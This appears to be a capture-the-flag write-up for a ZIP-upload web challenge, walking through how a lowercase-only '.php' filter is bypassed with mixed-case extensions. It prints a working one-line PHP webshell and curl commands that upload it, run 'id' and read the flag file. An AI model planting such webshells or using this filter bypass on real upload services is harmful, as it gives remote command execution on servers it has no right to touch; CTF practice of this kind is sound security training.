
## Challenge Description

The application provides a ZIP file upload interface for "safe extraction and analysis." Users can upload ZIP archives which are then extracted and the contents displayed.

## Solution

**Testing the Upload Mechanism**

First, I tested the basic functionality by uploading a ZIP file containing a simple text file (`demo.txt`). The application successfully extracted the file and made it accessible at `/uploads/<random_hash>/demo.txt`. This confirmed that:
- ZIP extraction is working
- Extracted files are served from `/uploads/<hash>/` directory
- Non-PHP files are accessible via HTTP

**Attempting PHP Shell Upload**

Next, I created a basic PHP webshell and uploaded it:
```php
<?php system($_GET["cmd"] ?? ""); ?>
```

I packaged this as `shell.php` in a ZIP file and uploaded it. The file appeared in the extraction results, but when I tried to access it at `/uploads/<hash>/shell.php`, the server returned a **404 Not Found** error. This indicated that the server was actively deleting or blocking `.php` files after extraction.

**Finding the Bypass - Case Sensitivity Issue**

After researching file upload bypass techniques, I discovered that many file filters only check for lowercase extensions. I tested this by renaming the file to `shell.PHP` (with all uppercase) and uploaded it again.

This time, the file uploaded and the server's filter was case-sensitive and only blocked `.php` (lowercase), allowing `.PHP`, `.PhP`, `.pHp`, and other case variations through.

**Exploiting the Vulnerability**

With the shell accessible, I executed commands via the `cmd` parameter:

```bash
# Upload the case-bypassed shell
curl -X POST http://52.59.124.14:5008/ -F zipfile=@shell_case.zip

# Execute commands
curl "http://52.59.124.14:5008/uploads/<hash>/shell.PhP?cmd=id"
# Output: uid=1000(webuser) gid=1000(webuser) groups=1000(webuser)

# Get the flag
curl "http://52.59.124.14:5008/uploads/<hash>/shell.PhP?cmd=cat+/flag.txt"
# Output: ENO{R4C1NG_UPL04D5_4R3_FUN}
```